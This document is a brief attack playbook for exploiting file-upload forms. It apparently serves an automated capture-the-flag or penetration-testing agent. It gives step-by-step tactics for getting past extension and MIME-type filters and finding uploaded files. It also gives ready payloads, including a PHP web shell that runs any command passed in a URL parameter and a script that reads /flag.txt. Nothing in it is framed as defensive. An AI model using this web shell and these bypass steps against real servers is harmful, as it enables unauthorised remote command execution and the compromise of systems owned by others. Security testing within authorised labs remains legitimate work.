# Attack Guide: File Upload
Tags: arbitrary_file_upload, file upload, webshell, php upload

## Strategy
1. Find a file upload form (check forms list for type=file inputs).
2. Determine what the server might execute: PHP, Python, JSP, ASPX.
3. Upload a server-side script. If rejected by extension, try: .php5, .phtml, .shtml, .phar.
4. If content-type filtered: change the MIME type in the upload but keep the extension.
5. After upload: find the file path from the response or try /uploads/, /files/, /static/.
6. Trigger execution by requesting the uploaded file with a command parameter.

## Payloads
- Basic PHP shell: FILE:shell.php:<?php system($_GET['cmd']); ?>
- Auto flag reader: FILE:flag_reader.php:<?php system('cat /flag.txt'); ?>
- Extension bypass: .php5, .phtml, .phar, .shtml
